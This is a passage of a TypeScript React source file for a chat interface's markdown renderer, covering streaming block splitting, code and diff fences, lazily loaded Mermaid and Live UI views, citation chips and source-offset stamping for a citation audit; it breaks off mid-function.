"use client";

import * as React from "react";
import nextDynamic from "next/dynamic";
import ReactMarkdown, { type Components, type Options } from "react-markdown";
import remarkGfm from "remark-gfm";
import remarkMath from "remark-math";
import { protectCurrency, remarkRestoreCurrency } from "@/components/chat/markdown-currency";
import { useContentPlugins } from "@/components/chat/markdown-plugins";
import { AicssCodeBlock, CodeCopyButton, splitHighlightedLines } from "@/components/aicss/code-block";
import { FileDiff, parseUnifiedDiff } from "@/components/aicss/file-diff";
import { diffFilename, fenceFilename, hideDanglingLink } from "@/lib/markdown-fence";

/*
 * Mermaid: split out of the chat bundle (most conversations never draw one).
 * `ssr: false` because it does its work in a sandboxed iframe.
 */
/*
 * Live UI (docs/design/LIVE_UI.md): an interactive view from a ```live-ui
 * fence, and the renderer for old ```juno-visual fences in saved replies
 * (converted by live-ui/legacy/convert.ts). Split out because most conversations
 * never draw one — with a skeleton of the view's own shape while it loads, so
 * the transcript does not jump when it arrives.
 */
const LiveUIBlock = nextDynamic(
  () => import("@/components/chat/live-ui/live-ui-block").then((m) => m.LiveUIBlock),
  {
    ssr: false,
    loading: () => (
      <div className="my-6 flex flex-col gap-3 border-y border-hairline py-5" aria-hidden>
        <div className="skeleton h-4 w-40 rounded-control" />
        <div className="skeleton h-9 w-full rounded-control" />
      </div>
    ),
  },
);
const LiveHtmlEscape = nextDynamic(
  () => import("@/components/chat/live-ui/live-html-escape").then((m) => m.LiveHtmlEscape),
  {
    ssr: false,
    loading: () => (
      <div className="my-6 flex flex-col gap-3 rounded-card border border-subtle bg-surface-2 p-5" aria-hidden>
        <div className="skeleton h-4 w-40 rounded-control" />
        <div className="skeleton h-44 w-full rounded-field" />
      </div>
    ),
  },
);
const MermaidBlock = nextDynamic(
  () => import("@/components/chat/mermaid-block").then((m) => m.MermaidBlock),
  {
    ssr: false,
    loading: () => (
      <div className="my-4 flex min-h-[220px] flex-col items-center justify-center gap-2 rounded-card border border-border/60 bg-muted/40 p-6" aria-hidden>
        <div className="skeleton h-4 w-36 rounded-control" />
        <div className="skeleton h-28 w-full max-w-md rounded-control" />
      </div>
    ),
  },
);
import { PanelRightOpen } from "@/components/ui/icons";
import { SourceChip } from "@/components/chat/source-chip";
import { PhraseWithArgs, usePhrase } from "@/lib/i18n-phrase";
import { DEMOTED_HEADINGS } from "@/lib/markdown-headings";
import { cn } from "@/lib/utils";
import { allowedImageKeys, imageDecision } from "@/lib/web/image-policy";
import type { ClientSource } from "@/types/chat";
import { fenceMatchesWrittenFile } from "@/lib/chat/tool-receipt";
import { isLiveHtmlFence, isLiveUIFence } from "@/lib/live-ui/fence";
import { CodeRunButton, CodeRunOutput, useCodeRun } from "@/components/chat/code-run";
import { isLegacyVisualFence, legacyVisualSource } from "@/lib/live-ui/legacy/convert";

export const MARKDOWN_COPY = {
  /** Followed by the image's host: "Image from example.com". */
  imageFrom: "Image from",
  /** The name of a table wide enough to scroll sideways (`ScrollTable`). */
  tableRegion: "Scrollable table",
} as const;

/** Pull the `language-xxx` hint rehype-highlight writes onto the inner <code>. */
function langOf(children: React.ReactNode): string {
  const child = React.Children.toArray(children)[0] as
    | React.ReactElement<{ className?: string }>
    | undefined;
  const cls = child?.props?.className ?? "";
  return /language-([\w-]+)/.exec(cls)?.[1] ?? "";
}

/**
 * A figure's leading sign, set outside the tabular figures. Figure columns
 * (right or centre aligned) take `tabular-nums` (globals.css), and that made
 * Inter's hyphen-minus as wide as a digit, so "-25%" read "- 25%". The sign
 * keeps its proportional width; the text is untouched, so a copied cell is
 * still "-25%".
 */
export function tightLeadingSign(children: React.ReactNode): React.ReactNode {
  const parts = React.Children.toArray(children);
  const first = parts[0];
  if (typeof first !== "string") return children;
  const match = /^(\s*)([-+\u2212])(?=\s?[\d$€£¥.])/u.exec(first);
  if (!match) return children;
  const [lead, space, sign] = match;
  return [
    space,
    <span key="sign" className="[font-variant-numeric:normal]">
      {sign}
    </span>,
    first.slice(lead.length),
    ...parts.slice(1),
  ];
}

function textOf(node: React.ReactNode): string {
  if (typeof node === "string" || typeof node === "number") return String(node);
  if (Array.isArray(node)) return node.map(textOf).join("");
  if (React.isValidElement<{ children?: React.ReactNode }>(node)) return textOf(node.props.children);
  return "";
}

type Fence = { char: string; length: number };

/** CommonMark-ish fence tracking: fence state after seeing `line`. */
function trackFence(fence: Fence | null, line: string): Fence | null {
  const match = /^ {0,3}(`{3,}|~{3,})/.exec(line);
  if (!match) return fence;
  const marker = match[1];
  const rest = line.slice(match[0].length);
  if (fence) {
    const closes = marker[0] === fence.char && marker.length >= fence.length && rest.trim() === "";
    return closes ? null : fence;
  }
  // A backtick fence's info string can't contain backticks (e.g. inline ```code```).
  if (marker[0] === "`" && rest.includes("`")) return fence;
  return { char: marker[0], length: marker.length };
}

/**
 * Normalize the `\(…\)` / `\[…\]` LaTeX delimiters many models emit into the
 * `$…$` / `$$…$$` form remark-math understands — leaving fenced code blocks and
 * inline code spans untouched so literal backslash-brackets in code survive.
 */
function normalizeMathDelimiters(markdown: string): string {
  if (!markdown.includes("\\(") && !markdown.includes("\\[")) return markdown;
  let fence: Fence | null = null;
  return markdown
    .split("\n")
    .map((line) => {
      const wasInFence = fence !== null;
      fence = trackFence(fence, line);
      // Leave fence markers and any line inside a fenced block verbatim.
      if (wasInFence || fence !== null) return line;
      // Transform only the segments outside inline code spans. In a JS replacement
      // string `$$` is a literal `$`, so `$$$$` emits `$$` and `$$` emits `$`.
      return line
        .split(/(`[^`]*`)/g)
        .map((seg) =>
          seg.startsWith("`")
            ? seg
            : seg
                .replace(/\\\[/g, "$$$$")
                .replace(/\\\]/g, "$$$$")
                .replace(/\\\(/g, "$$")
                .replace(/\\\)/g, "$$"),
        )
        .join("");
    })
    .join("\n");
}

export interface SourceBlock {
  text: string;
  /** Where this block's first character sits in the markdown it was cut from. */
  offset: number;
  /** True only when this block ends inside an unclosed code fence while streaming. */
  unclosedFence: boolean;
}

/**
 * Split raw markdown into stable top-level blocks — on blank lines, keeping
 * fenced code intact and indented continuations (nested list content) attached —
 * so streaming only re-parses the final, still-growing block.
 *
 * Each block carries the offset it was cut at, which is what lets a character
 * position in the SOURCE be turned back into an element in the rendered DOM
 * (see `rehypeSourceOffsets`). Without it every block's parse positions start
 * again at zero and the twelfth paragraph of a report claims to begin at
 * character 0, which is the same answer as the first paragraph.
 */
export function splitIntoBlocks(markdown: string): SourceBlock[] {
  const lines = markdown.split("\n");
  const blocks: SourceBlock[] = [];
  let current: string[] = [];
  // Offset of the first line held in `current`, and of the line being read.
  let start = 0;
  let cursor = 0;
  let fence: Fence | null = null;

  for (let i = 0; i < lines.length; i++) {
    const line = lines[i];
    const lineStart = cursor;
    // `split("\n")` ate one character per line; the offsets have to put it back.
    cursor += line.length + 1;
    const wasInFence = fence !== null;
    fence = trackFence(fence, line);
    if (!wasInFence && fence === null && line.trim() === "") {
      if (current.length === 0) continue;
      const next = lines.slice(i + 1).find((l) => l.trim() !== "");
      // An indented follow-up line continues the current block (list/quote content).
      if (next !== undefined && /^[ \t]/.test(next)) current.push(line);
      else {
        blocks.push({ text: current.join("\n"), offset: start, unclosedFence: false });
        current = [];
      }
      continue;
    }
    if (current.length === 0) start = lineStart;
    current.push(line);
  }
  if (current.length > 0) blocks.push({ text: current.join("\n"), offset: start, unclosedFence: fence !== null });
  return blocks;
}

/**
 * Cheaply close dangling markdown in the still-growing final block so streaming
 * text doesn't flash raw fences, backticks, or `**` markers.
 */
/**
 * A trailing line that is still only the START of some markdown construct
 * renders as the wrong thing for a frame or two: a lone `-` under a line of
 * text is a setext underline (the paragraph flashes into a heading), a lone
 * `#` an empty heading, `1.` an empty list, a pipe the raw first cell of a
 * table. Held back until the line says what it is.
 */
const HALF_FORMED_LINE = /^[ \t]*(?:[-=*_+]{1,2}|#{1,6}|\d{1,3}[.)]?|`{1,2}|~{1,2}|>|\|)[ \t]*$/;

/**
 * A table whose delimiter row has not arrived yet is a paragraph of pipes.
 * Hide its header line(s) until `| --- |` lands; from then on it renders as
 * a table and grows a row at a time.
 */
function holdUnfinishedTable(block: string): string {
  const lines = block.split("\n");
  let start = lines.length;
  while (start > 0 && /^[ \t]*\|/.test(lines[start - 1])) start--;
  if (start === lines.length) return block;
  const table = lines.slice(start);
  if (table.length >= 2 && /^[ \t]*\|?[ \t]*:?-{3,}/.test(table[1])) return block;
  return lines.slice(0, start).join("\n");
}

function closeDangling(block: string): string {
  let fence: Fence | null = null;
  for (const line of block.split("\n")) fence = trackFence(fence, line);
  if (fence) return `${block}\n${fence.char.repeat(fence.length)}`;
  const lines = block.split("\n");
  if (lines.length > 0 && HALF_FORMED_LINE.test(lines[lines.length - 1])) block = lines.slice(0, -1).join("\n");
  block = holdUnfinishedTable(block);
  let closed = hideDanglingLink(block);
  if ((closed.match(/(?<!\\)`/g) ?? []).length % 2 === 1) closed += "`";
  // Count `**` outside code spans so `a ** b` in inline code doesn't miscount.
  const inline = closed.replace(/(?<!\\)`[^`]*`/g, "");
  if ((inline.match(/\*\*/g) ?? []).length % 2 === 1) closed += "**";
  // Close a dangling math delimiter (display `$$` before inline `$`) so KaTeX
  // source doesn't flash raw while the expression is still streaming in.
  const math = inline.replace(/\\\$/g, "");
  if ((math.match(/\$\$/g) ?? []).length % 2 === 1) closed += "$$";
  else if ((math.replace(/\$\$/g, "").match(/\$/g) ?? []).length % 2 === 1) closed += "$";
  return closed;
}

/**
 * Whether the message this markdown belongs to is still streaming.
 *
 * A context rather than a prop threaded through `components`, and that is
 * load-bearing: react-markdown treats each entry in `components` as a
 * component TYPE, so a `pre` built in a `useMemo` keyed on `streaming` was a
 * new type the moment the reply finished, and every code block in it
 * unmounted and mounted again. That threw away the block's own state (wrap,
 * expanded, the copy receipt) at exactly the moment a reader reaches for it.
 */
const StreamingContext = React.createContext(false);
/** True only for the block whose fence has not yet closed while streaming. */
const UnclosedFenceContext = React.createContext(false);
/** Paths this turn's write receipts already carry (`writtenPaths`). A fence
 *  that names one of them is the same file a second time. */
const WrittenFilesContext = React.createContext<ReadonlySet<string> | null>(null);

export interface PromoteCodeBlockRequest {
  code: string;
  language: string;
  filename?: string;
  isDiff?: boolean;
}

/**
 * Stable context (never invalidating react-markdown `components` memo) so
 * workspace surfaces (ChatView / CodeWorkspace) can offer "Edit in Split" on
 * settled fenced code & diff blocks without dead buttons on /share pages.
 */
const PromoteCodeContext = React.createContext<((req: PromoteCodeBlockRequest) => void) | null>(null);

export function PromoteCodeProvider({
  onPromote,
  children,
}: {
  onPromote: ((req: PromoteCodeBlockRequest) => void) | null;
  children: React.ReactNode;
}) {
  return <PromoteCodeContext.Provider value={onPromote}>{children}</PromoteCodeContext.Provider>;
}

function PromoteCodeButton({
  req,
  onPromote,
}: {
  req: PromoteCodeBlockRequest;
  onPromote: (req: PromoteCodeBlockRequest) => void;
}) {
  const label = req.isDiff ? "Inspect diff in split workspace" : "Open in split patch session";
  return (
    <button
      type="button"
      onClick={() => onPromote(req)}
      aria-label={label}
      title={label}
      data-promote-code=""
      className="aicss-cb-copy pressable motion-reduce:active:scale-100"
    >
      <PanelRightOpen className="size-3.5" aria-hidden />
      <span className="hidden sm:inline">{req.isDiff ? "Split" : "Edit"}</span>
    </button>
  );
}

/**
 * A fence that repeats a file a write receipt above already carries: one
 * line, with the file one press away. Never dropped, because the receipt's
 * diff is the change and this may be the whole file, but never printed in
 * full by default either: the answer stays the hero, the file stays a receipt.
 */
function WrittenFileFence({ filename, children }: { filename: string; children: React.ReactNode }) {
  const [shown, setShown] = React.useState(false);
  if (shown) return <>{children}</>;
  return (
    <p className="my-3 flex min-w-0 items-baseline gap-2 text-caption text-muted-foreground">
      <span className="min-w-0 truncate">
        <span className="font-mono text-muted-foreground">{filename}</span> is in the changes above.
      </span>
      <button
        type="button"
        onClick={() => setShown(true)}
        className="shrink-0 underline-offset-4 transition-colors duration-fast ease-out-soft hover:text-foreground hover:underline"
      >
        Show file
      </button>
    </p>
  );
}

/** `ts:src/auth.ts` → lang `ts`, meta `title="src/auth.ts"`, so the highlighter
 *  still finds the language and the header still finds the file. */
function remarkFenceFilename() {
  const walk = (node: MdNode & { lang?: string | null; meta?: string | null }) => {
    if (node.type === "code" && node.lang && node.lang.includes(":")) {
      const at = node.lang.indexOf(":");
      const file = node.lang.slice(at + 1);
      node.lang = node.lang.slice(0, at);
      if (file && !fenceFilename(node.meta ?? undefined)) {
        node.meta = `title="${file}"${node.meta ? ` ${node.meta}` : ""}`;
      }
    }
    for (const child of node.children ?? []) walk(child);
  };
  return function transformer(tree: MdNode) {
    walk(tree);
  };
}

type HastCode = { type: string; tagName?: string; data?: { meta?: string | null } };

/**
 * A fenced block.
 *
 * Code goes into AIcss's shell: a header that names the file (when the fence
 * declared one) and the language, Wrap when a line overflows, and Copy; a
 * numbered gutter past eight lines; and, past 28 lines, the clamp ("Show all
 * N lines"). Highlighting is preserved through `splitHighlightedLines`, which
 * cuts rehype-highlight's token tree at the newlines instead of re-highlighting
 * per line (which would break every multi-line string and block comment).
 *
 * A `diff` / `patch` fence is a change, not a listing, so it takes the diff
 * shell: two number columns, the sign bar, the add/remove tints and the
 * +N −M stat in the header. The same one Code draws a file write with.
 */
function CodeBlock({ children, node }: { children: React.ReactNode; node?: { children?: HastCode[] } }) {
  const streaming = React.useContext(StreamingContext);
  const unclosedFence = React.useContext(UnclosedFenceContext);
  // A closed Live UI / HTML fence stops "building" the instant its closing ```
  // lands, even while trailing prose after the fence is still streaming.
  const fenceStreaming = streaming && unclosedFence;
  // Seeded once. A block that arrived on screen mid-stream stays open when the
  // fence closes; one loaded from history opens clamped. Clamping a block the
  // reader just watched stream in would snap the page up under them.
  const [streamedIn] = React.useState(streaming);
  const lang = langOf(children);
  const raw = textOf(children).replace(/\n$/, "");
  const meta = node?.children?.find((c) => c.tagName === "code")?.data?.meta ?? undefined;
  const filename = fenceFilename(meta);
  const written = React.useContext(WrittenFilesContext);
  const onPromoteCode = React.useContext(PromoteCodeContext);
  // Run the block where it stands (code-run.tsx); never while it is still arriving.
  const runner = useCodeRun(lang);
  const lowerLang = lang.toLowerCase();
  if (
    !streaming &&
    filename &&
    written &&
    lowerLang !== "diff" &&
    lowerLang !== "patch" &&
    fenceMatchesWrittenFile(filename, written)
  ) {
    return (
      <WrittenFileFence filename={filename}>
        <AicssCodeBlock
          className="my-4"
          label={lang}
          filename={filename}
          code={raw}
          lines={splitHighlightedLines(children)}
          collapsible
          defaultExpanded
        />
      </WrittenFileFence>
    );
  }

  if (isLegacyVisualFence(lang)) {
    // Legacy, history only: the old visual JSON drawn as the Live UI view it maps to.
    return <LiveUIBlock source={legacyVisualSource(raw, fenceStreaming)} streaming={fenceStreaming} />;
  }

  if (isLiveHtmlFence(lang)) {
    return <LiveHtmlEscape source={raw} streaming={fenceStreaming} />;
  }

  if (isLiveUIFence(lang)) {
    return <LiveUIBlock source={raw} streaming={fenceStreaming} />;
  }

  const isMermaid = lang.toLowerCase() === "mermaid";
  if (isMermaid && !streaming) {
    return <MermaidBlock code={raw} />;
  }

  const lower = lang.toLowerCase();
  if ((lower === "diff" || lower === "patch") && raw.trim()) {
    const file = filename ?? diffFilename(raw) ?? "Changes";
    return (
      <FileDiff
        className="aicss-diff--wrap my-4"
        file={file}
        rows={parseUnifiedDiff(raw)}
        code={raw}
        action={
          <>
            {!streaming && onPromoteCode && (
              <PromoteCodeButton
                req={{ code: raw, language: lower, filename: file, isDiff: true }}
                onPromote={onPromoteCode}
              />
            )}
            <CodeCopyButton code={raw} label="Copy diff" />
          </>
        }
      />
    );
  }

  const runnable = !streaming && !isMermaid && runner.target !== null && raw.trim().length > 0;
  const canPromote = !streaming && !isMermaid && Boolean(onPromoteCode) && raw.trim().length > 0;
  const block = (
    <AicssCodeBlock
      className={runnable && runner.open ? "m-0 rounded-none" : "my-4"}
      label={lang}
      filename={filename}
      code={raw}
      // Highlighted mid-stream too. `closeDangling` closes the fence on every
      // delta, so rehype-highlight has already run on the fence's text by the
      // time it reaches here — the split is stable per line and costs nothing
      // extra. Skipping it while streaming (which this used to do) meant the
      // block sat monochrome until the closing fence landed, then recoloured
      // all at once, which read as a glitch at the end of every code answer.
      lines={splitHighlightedLines(children)}
      collapsible
      defaultExpanded={streamedIn}
      action={
        isMermaid ? (
          <span className="px-2 py-1 text-caption text-muted-foreground">
            Diagram renders when complete
          </span>
        ) : (runnable && runner.target) || canPromote ? (
          <>
            {runnable && runner.target && <CodeRunButton label={runner.target.label} onRun={runner.run} />}
            {canPromote && onPromoteCode && (
              <PromoteCodeButton
                req={{ code: raw, language: lang || "text", filename }}
                onPromote={onPromoteCode}
              />
            )}
            <CodeCopyButton code={raw} />
          </>
        ) : undefined
      }
    />
  );
  if (!runnable || !runner.open || !runner.target) return block;
  // One surface: the block, a hairline, then its output (code-run-output.tsx).
  return (
    <div className="my-4 overflow-hidden rounded-menu bg-secondary">
      {block}
      <CodeRunOutput target={runner.target} code={raw} nonce={runner.nonce} onClose={runner.close} />
    </div>
  );
}

/*
 * ---- Inline citations -------------------------------------------------------
 * `buildResearchContext` (deep-research.ts) hands the model a 1-based numbered
 * source list and asks it to cite as `[1]`/`[2][3]`, so on THAT path a marker maps
 * to `sources[n - 1]` BY POSITION. Those markers become favicon chips.
 *
 * It is the ONLY path with that contract (the dead `buildSearchContext` that
 * had the same shape is gone from web-search.ts). On the native-search
 * paths (Claude/Gemini/xAI provider tools) sources arrive from grounding metadata
 * and the model is never shown an index, so a `[1]` there is coincidental prose and
 * resolving it positionally would attach a confidently WRONG source to a claim.
 *
 * Hence chips render only for sources flagged `cited` (see ClientSource). Anything
 * unflagged, unresolvable, or out of range stays literal text.
 */

/** mdast doesn't model custom nodes, so the walk uses a structural shape instead. */
type MdNode = {
  type: string;
  value?: string;
  children?: MdNode[];
  data?: { hName?: string; hProperties?: Record<string, string> };
};

const CITATION_RE = /\[(\d{1,3})\]/g;

/**
 * The marker a rendered citation chip wears in the DOM.
 *
 * A constant rather than the literal it was, because it is now load-bearing in
 * two places at once: it is how a chip is recognised on the way IN, and how it
 * is skipped on the way back OUT (`readAnchoredText` below). A chip is text the
 * RENDERER injected — it draws its source number as a digit — so a paragraph
 * ending "…rose sharply[3]." reads back as "…rose sharply3." unless it is left
 * out, and then matches no claim the audit ever extracted.
 */
const CITATION_ATTR = "data-cite";

/** Citation-marked pieces of `value`, or null when it holds no resolvable marker. */
function splitCitations(value: string, sourceCount: number): MdNode[] | null {
  if (!value.includes("[")) return null;
  const out: MdNode[] = [];
  let last = 0;
  CITATION_RE.lastIndex = 0;
  for (let m = CITATION_RE.exec(value); m; m = CITATION_RE.exec(value)) {
    const index = Number(m[1]);
    // Models invent indices past the list they were given. Leave those as the
    // literal text the model wrote rather than render a chip pointing nowhere.
    if (index < 1 || index > sourceCount) continue;
    if (m.index > last) out.push({ type: "text", value: value.slice(last, m.index) });
    out.push({
      type: "junoCitation",
      // An unknown mdast node carrying hName/hProperties survives mdast→hast as
      // this element, which the `span` component below picks back up.
      data: { hName: "span", hProperties: { [CITATION_ATTR]: String(index) } },
      children: [],
    });
    last = m.index + m[0].length;
  }
  if (out.length === 0) return null;
  if (last < value.length) out.push({ type: "text", value: value.slice(last) });
  return glueCitations(out);
}

/** The class that keeps a citation run on the line of the word it cites. */
export const CITE_GLUE_CLASS = "cite-glue";

/**
 * Keeps each run of chips with the word before it.
 *
 * A chip is an inline box, and a line may break before one, between two, or
 * after the word they cite, so "today [1][2][3]" used to wrap as "today [1]"
 * over "[2][3]", or leave "today" at the end of a line with its chips alone
 * at the start of the next. Each run of adjacent chips is wrapped, with the
 * last word before it, in a no-wrap span. The text is unchanged (the space
 * stays a space), so a block read back for the citation audit says exactly
 * what it said before.
 */
function glueCitations(nodes: MdNode[]): MdNode[] {
  const out: MdNode[] = [];
  for (let i = 0; i < nodes.length; ) {
    if (nodes[i].type !== "junoCitation") {
      out.push(nodes[i]);
      i++;
      continue;
    }
    const run: MdNode[] = [];
    while (i < nodes.length && nodes[i].type === "junoCitation") run.push(nodes[i++]);
    const before = out[out.length - 1];
    const lead: MdNode[] = [];
    if (before?.type === "text" && typeof before.value === "string") {
      // Only an ordinary word: gluing a 90-character identifier to its chips
      // would make one unbreakable run wider than the column.
      const word = before.value.match(/\S{1,24}\s*$/);
      if (word && word.index !== undefined && (word.index === 0 || /\s/.test(before.value[word.index - 1]))) {
        before.value = before.value.slice(0, word.index);
        if (!before.value) out.pop();
        lead.push({ type: "text", value: word[0] });
      }
    }
    out.push({
      type: "junoCitationGroup",
      data: { hName: "span", hProperties: { className: CITE_GLUE_CLASS } },
      children: [...lead, ...run],
    });
  }
  return out;
}

function remarkCitations(sourceCount: number) {
  const walk = (node: MdNode) => {
    const children = node.children;
    if (!children) return;
    // Inline code and math arrive as value-bearing nodes (not `text`), so they're
    // skipped for free. Link labels are skipped deliberately: a chip nested in
    // another link would be an unclickable link inside a link.
    if (node.type === "link" || node.type === "linkReference" || node.type === "definition") return;

    const out: MdNode[] = [];
    let changed = false;
    for (let i = 0; i < children.length; ) {
      if (children[i].type !== "text") {
        walk(children[i]);
        out.push(children[i]);
        i++;
        continue;
      }
      // Coalesce the whole run of adjacent text nodes before matching: micromark
      // can split a literal `[7]` across siblings when an earlier `[` fails to
      // resolve as a link, and a split marker still has to match.
      const start = i;
      let value = "";
      while (i < children.length && children[i].type === "text") value += children[i++].value ?? "";
      const pieces = splitCitations(value, sourceCount);
      if (pieces) {
        out.push(...pieces);
        changed = true;
      } else {
        out.push(...children.slice(start, i));
      }
    }
    if (changed) node.children = out;
  };
  return function attacher() {
    return function transformer(tree: MdNode) {
      walk(tree);
    };
  };
}

/**
 * An HTML comment is a note in the source, never words on the page. Nothing
 * here renders raw HTML, so a comment used to print verbatim: a saved
 * research report's `<!-- …section=… -->` markers showed as text in the
 * canvas preview and on its public page. Only a node that is nothing but
 * whole comments goes; one still open (mid-stream) stays text until it closes.
 */
export function isOnlyComments(value: string | undefined): boolean {
  // Walked, not stripped with a regex: each step must find a whole comment
  // (`<!--` up to the first `-->` after it) and only whitespace between them,
  // so nothing a removal could stitch back together ("<!<!---->--") counts.
  if (!value) return false;
  let rest = value.trim();
  if (!rest.startsWith("<!--")) return false;
  while (rest.length > 0) {
    if (!rest.startsWith("<!--")) return false;
    const end = rest.indexOf("-->", 4);
    if (end < 0) return false;
    rest = rest.slice(end + 3).trimStart();
  }
  return true;
}

function remarkDropComments() {
  const walk = (node: MdNode) => {
    if (!node.children) return;
    node.children = node.children.filter((child) => !(child.type === "html" && isOnlyComments(child.value)));
    for (const child of node.children) walk(child);
  };
  return function transformer(tree: MdNode) {
    walk(tree);
  };
}

// `remarkRestoreCurrency` gives back the dollars `protectCurrency` hid from
// remark-math (see markdown-currency.ts): prices are prose, not formulas.
const REMARK_PLUGINS = [remarkGfm, remarkMath, remarkRestoreCurrency, remarkFenceFilename, remarkDropComments] satisfies Options["remarkPlugins"];
/*
 * `rehypeHighlight` and `rehypeKatex` are NOT here.
 *
 * They were, and together they were about half the JavaScript the chat screen
 * downloaded before it could be used — a syntax highlighter and a maths
 * typesetter, fetched for every conversation whether or not one ever rendered
 * a fence or a formula. `markdown-plugins.ts` fetches each when a block's own
 * text says it is needed, and its header documents the trade and the two
 * sniffs. Both plugins' options (including `detect: false`, which has a long
 * story) moved there with them.
 */

/*
 * There is deliberately NO per-word element here. A previous version wrapped
 * every word of the still-growing block in a span with a blur/fade keyframe:
 * compositor-heavy on long answers (a `filter` layer per word), and it
 * restarted whenever react-markdown rebuilt the block. The arriving words are
 * inked in by StreamingMarkdown (stream-text.tsx) with highlight ranges over
 * the text nodes this renders, which touches none of them.
 */

/** hast doesn't ship types here either — same structural shape as MdNode. */
type HastNode = {
  type: string;
  tagName?: string;
  value?: string;
  properties?: Record<string, unknown>;
  /** micromark's parse positions, kept by mdast→hast for every parsed node. */
  position?: { start?: { offset?: number }; end?: { offset?: number } };
  children?: HastNode[];
};

/*
 * ---- Source offsets ---------------------------------------------------------
 * A rendered answer is the only copy of the text a reader is looking at, and
 * several things about that text are recorded as CHARACTER RANGES into the
 * markdown instead — `ResearchClaim.answerSpan` above all, which is where in
 * the answer a validated claim was extracted from. Markdown rendering normally
 * throws that mapping away: the DOM knows nothing about the string it came from.
 *
 * WHAT WAS REJECTED, and why. The obvious alternative is to skip offsets and
 * search the rendered text for the claim's own sentence. It cannot stand alone:
 * a report that says the same sentence twice (an executive summary that repeats
 * a finding, which is the house style of every report this renders) gives two
 * equally good matches and no way to choose, and choosing wrong in a CITATION
 * feature means telling a reader "this sentence is what source [3] backs" about
 * a sentence source [3] was never shown. So position locates and text verifies —
 * see `locateClaimInAnswer` in citation-audit.tsx, which refuses to point
 * anywhere when the two disagree.
 *
 * Stamped unconditionally rather than behind a prop: the audit strip is rendered
 * by MessageItem as a SIBLING of the answer with no channel between them, so an
 * opt-in flag would have to be threaded through a component that has no idea the
 * audit exists. Two data attributes per block is the cheaper price.
 */

/*
 * Offsets into the markdown this block was parsed from — start inclusive, end
 * exclusive. Not exported: the attribute names are an implementation detail of
 * `blocksForSourceOffset`, and a caller reading them itself would be a second
 * place that has to agree about what "contains this offset" means.
 */
const SOURCE_START_ATTR = "data-src-start";
const SOURCE_END_ATTR = "data-src-end";

/*
 * The elements a SENTENCE can live in, and deliberately not every positioned
 * node. Stamping inline nodes too (`strong`, `em`, `a`) would make the deepest
 * element containing a claim's first character an emphasis span half way through
 * the sentence — a smaller target that cannot pass the "does this element hold
 * the whole claim" check, so every emphasised sentence would go unlocatable.
 *
 * `pre` is absent because the `pre` component below rebuilds the node as
 * AicssCodeBlock and drops these attributes anyway, and a fenced block is not
 * prose a claim is drawn from.
 */
const SOURCE_OFFSET_TAGS = new Set([
  "p",
  "li",
  "h1",
  "h2",
  "h3",
  "h4",
  "h5",
  "h6",
  "blockquote",
  "td",
  "th",
  "dd",
  "dt",
  "figcaption",
]);

/**
 * Publish each block element's position in the source string.
 *
 * `base` is the block's own offset within the whole message, because each
 * MarkdownBlock parses one block in isolation and micromark numbers from zero
 * within whatever it was handed.
 *
 * The one place this is approximate is a block `normalizeMathDelimiters`
 * rewrote: `\(` becomes `$`, so positions after it are short by one per
 * delimiter. The block's own base offset is exact regardless (normalisation is
 * line-for-line and never moves a block boundary), so the error can only ever
 * pick a neighbouring element INSIDE the right block — which the caller's text
 * check then rejects rather than pointing at.
 */
function rehypeSourceOffsets(base: number) {
  const walk = (node: HastNode) => {
    if (node.type === "element" && node.tagName && SOURCE_OFFSET_TAGS.has(node.tagName)) {
      const start = node.position?.start?.offset;
      const end = node.position?.end?.offset;
      if (typeof start === "number" && typeof end === "number") {
        node.properties = {
          ...node.properties,
          [SOURCE_START_ATTR]: String(base + start),
          [SOURCE_END_ATTR]: String(base + end),
        };
      }
    }
    for (const child of node.children ?? []) walk(child);
  };
  // An attacher returning the transformer, the same shape `remarkCitations`
  // uses: a plugin entry is CALLED by unified to build its transformer, so
  // handing the array a bare transformer gets it invoked once at freeze time
  // with no tree at all.
  return function attacher() {
    return function transformer(tree: HastNode) {
      walk(tree);
    };
  };
}

/**
 * Every heading this renderer writes carries `data-md-heading` (h1–h6 here,
 * h3–h6 once DEMOTED_HEADINGS has renamed them). The prose rhythm's "close
 * under a heading" rules key on it (globals.css, research.css): a `+` rule
 * whose left side is only a tag makes Chrome restyle every sibling after an
 * inserted element, subtrees and all, on every insertion anywhere in the page,
 * every transcript row included (scripts/postcss/sibling-invalidation.cjs).
 */
export const MD_HEADING_ATTR = "data-md-heading";
const HEADING_TAGS = new Set(["h1", "h2", "h3", "h4", "h5", "h6"]);
export function rehypeMarkHeadings() {
  const walk = (node: HastNode) => {
    if (node.type === "element" && node.tagName && HEADING_TAGS.has(node.tagName)) {
      node.properties = { ...node.properties, [MD_HEADING_ATTR]: "" };
    }
    for (const child of node.children ?? []) walk(child);
  };
  return function transformer(tree: HastNode) {
    walk(tree);
  };
}

/**
 * The smallest stamped elements inside `root` whose source range covers
 * `offset`, innermost only.
 *
 * A list item's paragraph and the item around it both cover the same character,
 * and scrolling to the item when the paragraph is known would be throwing away
 * precision that is already in hand — so anything containing another hit is
 * dropped. More than one survivor is possible and is NOT an error: a message
 * renders one Markdown per text part and each part numbers from its own zero,
 * so the same offset legitimately names a block in each. Resolving that is the
 * caller's job, and the honest resolution is to refuse (see `locateClaimInAnswer`).
 */
export function blocksForSourceOffset(root: ParentNode, offset: number): HTMLElement[] {
  const hits = [...root.querySelectorAll<HTMLElement>(`[${SOURCE_START_ATTR}]`)].filter((el) => {
    const start = Number(el.getAttribute(SOURCE_START_ATTR));
    const end = Number(el.getAttribute(SOURCE_END_ATTR));
    return Number.isFinite(start) && Number.isFinite(end) && offset >= start && offset < end;
  });
  return hits.filter((el) => !hits.some((other) => other !== el && el.contains(other)));
}

/** A text node and where its data starts in the string `readAnchoredText` returned. */
export interface AnchoredTextSegment {
  node: Text;
  start: number;
}

/**
 * A block's prose as the SOURCE had it, plus the map back to the text nodes it
 * is spread across — so a match in the string can become a DOM Range.
 *
 * Citation chips are skipped whole (see CITATION_ATTR). Everything else is taken
 * verbatim, including KaTeX's twin HTML/MathML output, which double-prints an
 * expression; a claim containing maths therefore fails to match and goes
 * unlocatable rather than being pointed at with an offset that is out by the
 * length of a formula.
 */
export function readAnchoredText(block: HTMLElement): { text: string; segments: AnchoredTextSegment[] } {
  const walker = block.ownerDocument.createTreeWalker(block, NodeFilter.SHOW_ELEMENT | NodeFilter.SHOW_TEXT, {
    acceptNode: (node) =>
      node.nodeType === Node.ELEMENT_NODE
        ? // REJECT drops the whole subtree; SKIP would descend into the chip and
          // pick its index digit back up, which is the failure this exists to avoid.
          (node as Element).hasAttribute(CITATION_ATTR)
